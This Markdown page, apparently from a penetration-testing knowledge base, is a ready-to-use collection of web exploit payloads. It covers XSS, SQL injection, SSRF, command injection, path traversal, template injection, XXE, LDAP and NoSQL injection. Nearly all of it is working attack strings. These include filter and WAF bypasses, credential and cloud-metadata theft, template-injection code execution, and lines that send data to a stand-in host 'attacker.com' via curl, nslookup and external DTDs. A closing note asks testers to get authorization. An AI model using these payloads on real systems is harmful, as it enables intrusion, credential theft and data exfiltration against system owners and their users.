# Payloads

> Curated collection of exploit payloads for various vulnerability types.

## Overview

This section contains ready-to-use payloads for testing common web vulnerabilities. Always ensure you have proper authorization before using these payloads.

## Table of Contents

- [XSS Payloads](#xss-payloads)
- [SQL Injection Payloads](#sql-injection-payloads)
- [SSRF Payloads](#ssrf-payloads)
- [Command Injection Payloads](#command-injection-payloads)
- [Path Traversal Payloads](#path-traversal-payloads)
- [Template Injection Payloads](#template-injection-payloads)
- [XXE Payloads](#xxe-payloads)
- [LDAP Injection Payloads](#ldap-injection-payloads)
- [NoSQL Injection Payloads](#nosql-injection-payloads)

---

## XSS Payloads

### Basic XSS

```html
<script>alert(1)</script>
<script>alert(document.domain)</script>
<script>alert(document.cookie)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<body onload=alert(1)>
<iframe src=javascript:alert(1)>
<input onfocus=alert(1) autofocus>
<select onfocus=alert(1) autofocus>
<textarea onfocus=alert(1) autofocus>
<marquee onstart=alert(1)>
<details open ontoggle=alert(1)>
```

### Filter Bypass

```html
<scr<script>ipt>alert(1)</script>
<ScRiPt>alert(1)</ScRiPt>
<script>alert(String.fromCharCode(88,83,83))</script>
<IMG SRC=j&#x61;vascript:alert(1)>
<IMG SRC=&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;&#97;&#108;&#101;&#114;&#116;&#40;&#49;&#41;>
<img src=x onerror="alert(1)">
<img src=x onerror='alert(1)'>
<svg><script>alert&#40;1)</script>
<svg><script>alert&#x28;1)</script>
```

### Context-specific

```html
<!-- HTML context -->
"><script>alert(1)</script>
'><script>alert(1)</script>

<!-- Attribute context -->
" autofocus onfocus=alert(1) x="
' autofocus onfocus=alert(1) x='
" onmouseover=alert(1) x="

<!-- JavaScript context -->
';alert(1);//
";alert(1);//
</script><script>alert(1)</script>

<!-- Event handler context -->
'-alert(1)-'
"-alert(1)-"
javascript:alert(1)

<!-- URL context -->
javascript:alert(1)
data:text/html,<script>alert(1)</script>
```

### WAF Bypass

```html
<svg/onload=alert(1)>
<iframe/src=javascript:alert(1)>
<img src=x onerror=alert`1`>
<script>alert(/XSS/)</script>
<script>eval(atob('YWxlcnQoMSk='))</script>
<object data="javascript:alert(1)">
<embed src="javascript:alert(1)">
```

### Polyglot

```html
jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */oNcliCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\x3csVg/<sVg/oNloAd=alert()//>\x3e
```

---

## SQL Injection Payloads

### Authentication Bypass

```sql
' OR '1'='1
' OR 1=1--
" OR "1"="1
" OR 1=1--
admin' OR '1'='1
admin' OR 1=1--
' OR 'x'='x
') OR ('x'='x
' OR ''='
admin'--
admin'#
' OR 1=1 LIMIT 1--
' UNION SELECT NULL, NULL--
```

### Error-based

```sql
' AND 1=CONVERT(int, (SELECT @@version))--
' AND 1=CAST((SELECT @@version) AS int)--
' UNION SELECT NULL, NULL WHERE 1=2 – -
' AND 1=2 UNION SELECT table_name,NULL FROM information_schema.tables--
```

### Union-based

```sql
' UNION SELECT NULL--
' UNION SELECT NULL,NULL--
' UNION SELECT NULL,NULL,NULL--
' UNION SELECT username,password FROM users--
' UNION SELECT table_name,column_name FROM information_schema.columns--
' UNION SELECT 1,2,3,4,5,6,7,8,9,10--
' UNION ALL SELECT NULL,NULL,NULL--
```

### Boolean-based Blind

```sql
' AND 1=1--
' AND 1=2--
' AND SUBSTRING((SELECT password FROM users WHERE username='admin'),1,1)='a
' AND ASCII(SUBSTRING((SELECT password FROM users LIMIT 1),1,1))>97--
' AND LENGTH(database())=5--
' AND (SELECT COUNT(*) FROM users)>0--
```

### Time-based Blind

```sql
' AND SLEEP(5)--
' AND IF(1=1,SLEEP(5),0)--
' OR IF(1=1,SLEEP(5),0)--
'; WAITFOR DELAY '00:00:05'--
' AND BENCHMARK(5000000,MD5('A'))--
' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--
```

### Database Fingerprinting

```sql
-- MySQL
' AND @@version--
' UNION SELECT @@version,NULL--

-- PostgreSQL
' AND version()~'PostgreSQL
' UNION SELECT version(),NULL--

-- MSSQL
' AND @@version--
'; EXEC xp_cmdshell('whoami')--

-- Oracle
' AND (SELECT banner FROM v$version)='
' UNION SELECT banner,NULL FROM v$version--
```

### Data Exfiltration

```sql
' UNION SELECT username,password FROM users--
' UNION SELECT table_name,NULL FROM information_schema.tables--
' UNION SELECT column_name,NULL FROM information_schema.columns WHERE table_name='users'--
' UNION SELECT CONCAT(username,':',password),NULL FROM users--
' UNION SELECT GROUP_CONCAT(username,0x3a,password),NULL FROM users--
```

---

## SSRF Payloads

### Basic SSRF

```
http://127.0.0.1
http://localhost
http://0.0.0.0
http://[::1]
http://127.1
http://0177.0.0.1
http://2130706433
http://0x7f000001
```

### Cloud Metadata

```
# AWS
http://169.254.169.254/latest/meta-data/
http://169.254.169.254/latest/user-data/
http://169.254.169.254/latest/meta-data/iam/security-credentials/
http://169.254.169.254/latest/meta-data/hostname
http://169.254.169.254/latest/meta-data/public-ipv4

# Google Cloud
http://metadata.google.internal/computeMetadata/v1/
http://metadata.google.internal/computeMetadata/v1/instance/
http://metadata.google.internal/computeMetadata/v1/project/

# Azure
http://169.254.169.254/metadata/instance?api-version=2021-02-01
http://169.254.169.254/metadata/identity/oauth2/token
```

### Bypass Filters

```
http://127.0.0.1:80
http://127.0.0.1:443
http://127.0.0.1:22
http://0:80
http://[::]:80
http://127.1:80
http://2130706433:80
http://0x7f.0x00.0x00.0x01
http://0x7f000001
http://017700000001
http://127.000.000.1
```

### Protocol Handlers

```
file:///etc/passwd
file:///c:/windows/win.ini
dict://localhost:11211/stat
gopher://127.0.0.1:6379/_INFO
ldap://localhost:389
ftp://internal.server/file.txt
```

### DNS Rebinding

```
http://spoofed.burpcollaborator.net
http://1ynrnhl.xip.io (resolves to 1.121.114.110)
http://www.example.com@attacker.com
http://attacker.com#www.example.com
```

---

## Command Injection Payloads

### Basic Command Injection

```bash
; ls
| ls
& ls
&& ls
|| ls
%0Als
`ls`
$(ls)
;id
|id
&id
&&id
```

### Chained Commands

```bash
; cat /etc/passwd
| cat /etc/passwd
& cat /etc/passwd
&& cat /etc/passwd
%0Acat%20/etc/passwd
`cat /etc/passwd`
$(cat /etc/passwd)
```

### Bypass Space Filtering

```bash
{cat,/etc/passwd}
cat</etc/passwd
cat$IFS/etc/passwd
cat${IFS}/etc/passwd
cat$IFS$9/etc/passwd
cat$IFS$1/etc/passwd
{cat,/etc/passwd}
X=$'cat\x20/etc/passwd'&&$X
```

### Bypass Keyword Filtering

```bash
c''at /etc/passwd
c\at /etc/passwd
c${u}at /etc/passwd
cat /e''tc/pa''sswd
cat /e\tc/pa\sswd
/???/??t /???/??ss??
```

### Blind Command Injection

```bash
; sleep 10
| sleep 10
& sleep 10 &
&& sleep 10
; ping -c 10 attacker.com
| nslookup attacker.com
& curl http://attacker.com?data=$(whoami)
```

---

## Path Traversal Payloads

### Basic Traversal

```
../
../../
../../../
../../../../
../../../../../
../../../../../../
```

### URL Encoded

```
..%2f
..%2f..%2f
..%2f..%2f..%2f
%2e%2e%2f
%2e%2e%2f%2e%2e%2f
%252e%252e%252f
```

### Double URL Encoded

```
..%252f
..%252f..%252f
%252e%252e%252f
```

### Windows Paths

```
..\
..\..\
..\..\..\
%2e%2e%5c
%2e%2e\
```

### Common Files to Access

```
/etc/passwd
/etc/shadow
/etc/hosts
/proc/self/environ
/var/log/apache2/access.log
C:\Windows\System32\drivers\etc\hosts
C:\Windows\win.ini
C:\boot.ini
```

### Advanced Payloads

```
....//
....\/
..;/
..%00/
..%0d/
..%5c
..\\
..////
```

---

## Template Injection Payloads

### Detection Payloads

```
{{7*7}}
${7*7}
<%= 7*7 %>
${{7*7}}
#{7*7}
{7*7}
```

### Jinja2 (Python)

```python
{{config}}
{{self}}
{{config.items()}}
{{''.__class__.__mro__}}
{{''.__class__.__mro__[1].__subclasses__()}}
{{request.application.__globals__.__builtins__}}
{{request.application.__globals__.__builtins__.__import__('os').popen('id').read()}}
{{cycler.__init__.__globals__.os.popen('id').read()}}
{{lipsum.__globals__['os'].popen('id').read()}}
```

### Twig (PHP)

```php
{{7*'7'}}
{{_self}}
{{_self.env}}
{{dump(app)}}
{{app.request.server.all|join(',')}}
{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}
{{_self.env.registerUndefinedFilterCallback("system")}}{{_self.env.getFilter("cat /etc/passwd")}}
```

### Freemarker (Java)

```java
${7*7}
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}
<#assign ex="freemarker.template.utility.ObjectConstructor"?new()>${ex("java.lang.ProcessBuilder","id").start()}
```

### Velocity (Java)

```java
#set($x='')
#set($rt=$x.class.forName('java.lang.Runtime'))
#set($chr=$x.class.forName('java.lang.Character'))
#set($str=$x.class.forName('java.lang.String'))
$rt.getRuntime().exec("id")
```

### Tornado (Python)

```python
{{7*7}}
{%import os%}{{os.popen("id").read()}}
{%import subprocess%}{{subprocess.check_output("id",shell=True)}}
```

---

## XXE Payloads

### Basic XXE

```xml
<?xml version="1.0"?>
<!DOCTYPE root [<!ENTITY test SYSTEM "file:///etc/passwd">]>
<root>&test;</root>
```

### Parameter Entity

```xml
<?xml version="1.0"?>
<!DOCTYPE root [
  <!ENTITY % file SYSTEM "file:///etc/passwd">
  <!ENTITY % dtd SYSTEM "http://attacker.com/evil.dtd">
  %dtd;
]>
<root>&send;</root>
```

### Blind XXE

```xml
<?xml version="1.0"?>
<!DOCTYPE root [
  <!ENTITY % remote SYSTEM "http://attacker.com/evil.dtd">
  %remote;
]>
<root></root>
```

### XXE via SVG

```xml
<?xml version="1.0" standalone="yes"?>
<!DOCTYPE test [ <!ENTITY xxe SYSTEM "file:///etc/passwd" > ]>
<svg width="500px" height="500px" xmlns="http://www.w3.org/2000/svg">
  <text font-size="16" x="0" y="16">&xxe;</text>
</svg>
```

### XXE for SSRF

```xml
<?xml version="1.0"?>
<!DOCTYPE root [<!ENTITY test SYSTEM "http://169.254.169.254/latest/meta-data/">]>
<root>&test;</root>
```

---

## LDAP Injection Payloads

### Authentication Bypass

```
*
*)(&
*))%00
admin)(&)
admin)(!(&(|
)(cn=*))
*()|&'
admin*
admin*)((|userpassword=*)
*)(uid=*))(|(uid=*
```

### Blind LDAP Injection

```
*)(objectClass=*
*)(uid=*
*)(|(uid=*
*)(cn=a*
*)(cn=b*
```

---

## NoSQL Injection Payloads

### MongoDB

```javascript
{"$ne": null}
{"$gt": ""}
{"$gte": ""}
{"$lt": ""}
{"$lte": ""}
{"$nin": []}
{"$ne": 1}
{"$where": "1==1"}
{"$or": [{"username": "admin"}, {"username": "administrator"}]}
```

### URL Parameters

```
username[$ne]=null&password[$ne]=null
username[$regex]=.*&password[$regex]=.*
username[$gt]=&password[$gt]=
username[$nin][]=admin&password[$ne]=null
```

### JavaScript Injection

```javascript
{$where: "this.username == 'admin'"}
{$where: "this.username == 'admin' || '1'=='1'"}
{$where: "sleep(5000)"}
```

---

## Usage Guidelines

- **Always get authorization** before testing
- **Start with benign payloads** to detect vulnerabilities
- **Escalate gradually** to more impactful tests
- **Document your findings** with clear proof-of-concept
- **Respect rate limits** and avoid DoS conditions
- **Clean up** any test data or files created

---

**Next Steps**: Check [Automation](../automation/) for payload delivery techniques and tool usage.
